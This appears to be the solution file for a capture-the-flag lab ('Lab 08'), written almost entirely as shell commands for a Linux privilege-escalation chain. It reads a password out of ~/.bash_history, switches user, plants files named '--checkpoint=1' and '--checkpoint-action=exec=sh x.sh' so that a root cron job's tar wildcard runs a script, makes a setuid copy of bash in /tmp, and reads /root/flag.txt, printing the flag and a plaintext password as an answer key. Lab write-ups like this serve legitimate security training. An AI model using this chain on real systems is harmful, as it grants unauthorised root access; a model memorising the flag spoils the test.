# Solution — Lab 08
cat ~/.bash_history                 # developer / Dev3l0per!99
su developer
cd /opt/app
echo 'cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb' > x.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh x.sh'
# wait ~60s for root cron 'tar czf ... *'
/tmp/rb -p ; cat /root/flag.txt     # NEXIS{ch41n_h1st0ry_t4r_wildc4rd}
